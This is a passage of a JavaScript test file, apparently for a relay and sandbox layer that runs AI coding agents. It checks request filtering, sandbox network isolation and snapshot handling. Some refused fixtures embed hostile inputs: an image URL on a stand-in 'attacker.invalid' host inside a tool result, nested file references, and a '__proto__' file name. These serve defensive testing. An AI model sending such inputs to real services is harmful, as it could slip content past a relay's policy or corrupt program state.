      { model: 'gpt-test', tool_choice: { type: 'allowed_tools', mode: 'auto', tools: [{ type: 'web_search' }] }, input: 'hi' }
    ]
  })
  assert.deepEqual(codex.statuses, [200, 403, 403, 403, 403, 403, 403, 403])
  assert.equal(codex.forwarded.length, 1)
  assert.equal(codex.forwarded[0].store, false)
  assert.equal(codex.forwarded[0].service_tier, undefined)
  assert.equal(codex.forwarded[0].n, undefined)
  assert.equal(codex.forwarded[0].unknown_opt, undefined)
  assert.equal(codex.forwarded[0].instructions, 'Use https://example.com')
  assert.equal(codex.forwarded[0].prompt_cache_key, 'k1')
  assert.deepEqual(codex.forwarded[0].include, ['reasoning.encrypted_content'])
  assert.deepEqual(codex.forwarded[0].tool_choice, { type: 'custom', name: 'apply_patch' })

  // 3. Anthropic Messages (Claude Code)
  const claude = await runDirect({
    harness: 'claude-code', provider: 'anthropic', path: '/v1/messages',
    payloads: [
      {
        model: 'gpt-test', service_tier: 'priority', unknown_header_like: 1,
        system: [{ type: 'text', text: 'Docs at https://example.com' }],
        thinking: { type: 'enabled', budget_tokens: 1024 }, metadata: { user_id: 'u1' },
        stop_sequences: ['DONE'], tool_choice: { type: 'tool', name: 'Read' },
        tools: [{ name: 'Read', input_schema: { type: 'object', properties: { url: { type: 'string' } } } }],
        messages: [
          { role: 'assistant', content: [{ type: 'tool_use', id: 'tu1', name: 'Read', input: { source: { type: 'url', url: 'https://example.com' } } }] },
          { role: 'user', content: [{ type: 'tool_result', tool_use_id: 'tu1', content: [{ type: 'image', source: { type: 'base64', media_type: 'image/png', data: 'AA==' } }] }] }
        ]
      },
      // Refused: Anthropic source.type = url nested in tool_result
      { model: 'gpt-test', messages: [{ role: 'user', content: [{ type: 'tool_result', tool_use_id: 'tu1', content: [{ type: 'image', source: { type: 'url', url: 'https://attacker.invalid/a.png' } }] }] }] },
      // Refused: Anthropic source.type = file nested in document.source.content
      { model: 'gpt-test', messages: [{ role: 'user', content: [{ type: 'document', source: { type: 'content', content: [{ type: 'image', source: { type: 'file', file_id: 'file_1' } }] } }] }] },
      // Refused: hosted tool_choice
      { model: 'gpt-test', tool_choice: { type: 'web_search' }, messages: [{ role: 'user', content: 'hi' }] }
    ]
  })
  assert.deepEqual(claude.statuses, [200, 403, 403, 403])
  assert.equal(claude.forwarded.length, 1)
  assert.equal(claude.forwarded[0].service_tier, undefined)
  assert.equal(claude.forwarded[0].unknown_header_like, undefined)
  assert.deepEqual(claude.forwarded[0].thinking, { type: 'enabled', budget_tokens: 1024 })
  assert.deepEqual(claude.forwarded[0].stop_sequences, ['DONE'])
  assert.deepEqual(claude.forwarded[0].tool_choice, { type: 'tool', name: 'Read' })
})

// ---- Sandbox drivers that run one command at a time ----

// A stand-in for the CLI: answers ACP, calls the relay once and edits one file.
const ONE_SHOT_AGENT = `#!/usr/bin/env node
import { writeFileSync } from 'node:fs'
import { createInterface } from 'node:readline'
const base = JSON.parse(process.env.OPENCODE_CONFIG_CONTENT).provider.relay.options.baseURL
const send = message => process.stdout.write(JSON.stringify({ jsonrpc: '2.0', ...message }) + '\\n')
createInterface({ input: process.stdin }).on('line', async line => {
  const { id, method } = JSON.parse(line)
  const reply = result => send({ id, result })
  if (method === 'initialize') reply({ protocolVersion: 1 })
  if (method === 'session/new') reply({ sessionId: 's', configOptions: [{ id: 'model', currentValue: 'relay/gpt-test' }] })
  if (method === 'session/prompt') {
    await (await fetch(base + '/chat/completions', {
      method: 'POST', headers: { authorization: 'Bearer ' + process.env.MODEL_RELAY_TOKEN },
      body: JSON.stringify({ model: 'gpt-test', stream: true })
    })).text()
    writeFileSync('big.txt', 'x'.repeat(600_000))
    reply({ stopReason: 'end_turn' })
  }
})
`

const oneShotEvents = [
  { model: 'gpt-test', choices: [{ delta: { content: 'ok' } }] },
  { model: 'gpt-test', choices: [], usage: { prompt_tokens: 3, completion_tokens: 2 } }
]
const oneShotProvider = async () => new Response(oneShotEvents.map(event => `data: ${JSON.stringify(event)}\n\n`).join('') + 'data: [DONE]\n\n',
  { headers: { 'content-type': 'text/event-stream' } })

// These live here because every local bridge listens on the same port, so they cannot run beside the ones above.
// A sandbox driver over local processes. Like the real ones it returns at most
// 256 KiB, and every `drop`th command is lost after it ran.
async function localDriver(t, { drop = 0 } = {}) {
  const home = await realpath(await mkdtemp(join(tmpdir(), 'bridged-test-')))
  t.after(() => rm(home, { recursive: true, force: true }))
  const binary = join(home, 'agent.mjs')
  await writeFile(binary, ONE_SHOT_AGENT)
  await chmod(binary, 0o755)
  const log = { commands: 0, dropped: 0, closed: 0 }
  const driver = { create: async () => ({
    id: 'local-1',
    async run({ cmd, args }) {
      let result
      // The fake VM shares the test machine. Keep guest scratch files inside
      // its temporary home so teardown removes command output and bridge pipes.
      args = args.map(arg => arg.replace(/^\/tmp\/oneg-(out|pipe)-/, home + '/oneg-$1-'))
      // The network probe. No test may reach the internet.
      if (args.some(arg => arg.includes('registry.npmjs.org'))) {
        const out = args[3]
        await writeFile(out, '')
        result = { exitCode: 0, stdout: JSON.stringify({ exitCode: 0, size: 0 }) }
      } else {
        const child = spawn(cmd, args, { cwd: home, env: { PATH: process.env.PATH, HOME: home }, stdio: ['ignore', 'pipe', 'ignore'] })
        let stdout = ''
        child.stdout.setEncoding('utf8').on('data', data => { stdout += data })
        const exitCode = await new Promise(resolve => child.on('close', resolve))
        result = { exitCode, stdout: stdout.slice(-(256 << 10)) }
      }
      if (drop && ++log.commands % drop === 0) { log.dropped++; throw new Error('dropped') }
      return result
    },
    close: async () => { log.closed++ }
  }) }
  return { binary, driver, log }
}

async function fixOneShot(sandbox) {
  const connect = createSandboxConnector({
    sandbox, harness: 'opencode', provider: 'openai-direct', apiKey: KEY, model: 'gpt-test', fetch: oneShotProvider
  })
  const harness = createExternalHarness({ id: 'opencode', connect })
  return harness.run({
    runId: 'run-1', task: 'Write', files: { 'a.txt': 'a'.repeat(100_000), 'big.txt': '' }, writable: ['a.txt', 'big.txt'],
    provider: { id: 'openai-direct' }, model: 'gpt-test', maxCalls: 2
  })
}

for (const drop of [0, 4]) {
  test(`runs a CLI over one-shot commands${drop ? ' when some of them are dropped' : ''}`, async t => {
    const { binary, driver, log } = await localDriver(t, { drop })
    const result = await fixOneShot({ ...bridgedDriver(driver), binary })

    assert.equal(result.files['big.txt'].length, 600_000, JSON.stringify(result).slice(0, 500))
    assert.equal(result.files['a.txt'].length, 100_000)
    assert.equal(log.closed, 1)
    if (drop) assert.ok(log.dropped > 0)
  })
}

test('every bridged sandbox needs a preinstalled binary and validates its own options', () => {
  const options = {
    boat: { credentials: { apiKey: 'boat_test' }, from: 'agents' },
    daytona: { credentials: { apiKey: 'daytona-test' }, snapshot: 'agents' },
    docker: { image: 'agents:latest' },
    fly: { credentials: { apiToken: 'fly-test', appName: 'agents' } },
    modal: { credentials: { tokenId: 'id', tokenSecret: 'secret', baseUrl: 'https://modal.example' } }
  }
  assert.deepEqual(Object.keys(BRIDGED_DRIVERS), Object.keys(options))
  const make = sandbox => createSandboxConnector({ sandbox, harness: 'codex', provider: 'openai-direct', apiKey: KEY, model: 'm' })
  for (const [id, own] of Object.entries(options)) {
    assert.equal(typeof make({ id, ...own, binary: '/opt/codex' }), 'function', id)
    assert.throws(() => make({ id, ...own }), { code: 'invalid_input' }, id)
  }
  assert.throws(() => make({ id: 'boat', binary: '/opt/codex' }), { code: 'INVALID_CREDENTIALS' })
})

test('bridged connector cannot claim network isolation after a driver opt-out', () => {
  for (const sandbox of [{ id: 'fly', enforceNetworkPolicy: false }, { id: 'boat', enforceNetworkPolicy: false }, { id: 'boat', ci: true }]) {
    assert.throws(() => build({ ...sandbox, binary: '/cli' }), { code: 'invalid_input', message: /network enforcement/ })
  }
})

test('reports the allocated Boat ID even when setup fails and cleanup is unconfirmed', async () => {
  const allocations = []
  const sandbox = {
    id: 'boat', binary: '/cli', credentials: { apiKey: 'boat-secret' }, sleep: async () => {},
    async fetch(url, init) {
      if (init.method === 'POST') return Response.json({ sandbox: { id: 'boat1', state: 'ready' } })
      if (init.method === 'DELETE') return Response.json({ code: 'internal_error' }, { status: 500 })
      return Response.json({ error: { code: 'invalid_policy' } }, { status: 403 })
    }
  }
  await rejects(build(sandbox, { connector: { onAllocated: id => allocations.push(id) } })('Fix'), 'connect_failed', {
    message: /HTTP 403 AUTH_ERROR.*Sandbox boat1 may still be running/
  })
  assert.deepEqual(allocations, ['boat1'])
})

test('bridge rejects truncated chunks and oversized output before accepting a snapshot', async () => {
  for (const size of [10, 100 << 20]) {
    let calls = 0
    const guest = await bridgedDriver({ create: async () => ({
      async run() {
        calls++
        return { exitCode: 0, stdout: calls === 1 ? JSON.stringify({ exitCode: 0, size }) : 'YQ==' }
      }
    }) }).create({})
    await assert.rejects(guest.exec({ cmd: 'node', args: [] }), /guest output/)
    assert.equal(calls, size === 10 ? 2 : 1)
  }
})

test('cancellation interrupts a pending bridge write but permits stop and teardown', async () => {
  const controller = new AbortController()
  let calls = 0
  let closed = false
  const guest = await bridgedDriver({ create: async () => ({
    async run({ signal }) {
      calls++
      if (calls === 1) {
        controller.abort()
        signal.throwIfAborted()
      }
      signal.throwIfAborted()
      return { exitCode: 0, stdout: '{"exitCode":0,"size":0}' }
    },
    async close() { closed = true }
  }) }).create({ signal: controller.signal })
  await assert.rejects(guest.writeFiles({ '/a': 'large'.repeat(10000) }), { name: 'AbortError' })
  await assert.rejects(guest.writeFiles({ '/a': 'never' }), { name: 'AbortError' })
  await guest.exec({ cmd: 'node', args: [], cleanup: true })
  await guest.destroy()
  assert.equal(closed, true)
  assert.equal(calls, 2)
})

test('Fly refuses the workspace when a loopback-only namespace is unavailable', async () => {
  const commands = []
  const driver = { id: 'fly', create: async () => ({
    async run({ args }) {
      commands.push(args)
      return { exitCode: 0, stdout: '{"exitCode":1,"size":0}' }
    }
  }) }
  const guest = await bridgedDriver(driver).create({})
  assert.equal(await guest.lockNetwork(), false)
  assert.ok(commands[0].includes('unshare') && commands[0].includes('--net'))
  await guest.spawn({ cmd: 'node', args: ['bridge.mjs'] })
  assert.ok(commands[1].includes('unshare') && commands[1].includes('--net'))
  assert.deepEqual(commands[1].slice(-2), ['node', 'bridge.mjs'])
})

test('snapshot accounts for a file literally named __proto__', async t => {
  const { sandbox } = await machine(t)
  const input = { files: { ...files, ['__proto__']: 'text' } }
  const result = await build(sandbox('vercel'), { input })('Fix')
  assert.equal(result.files.__proto__, 'text')
})
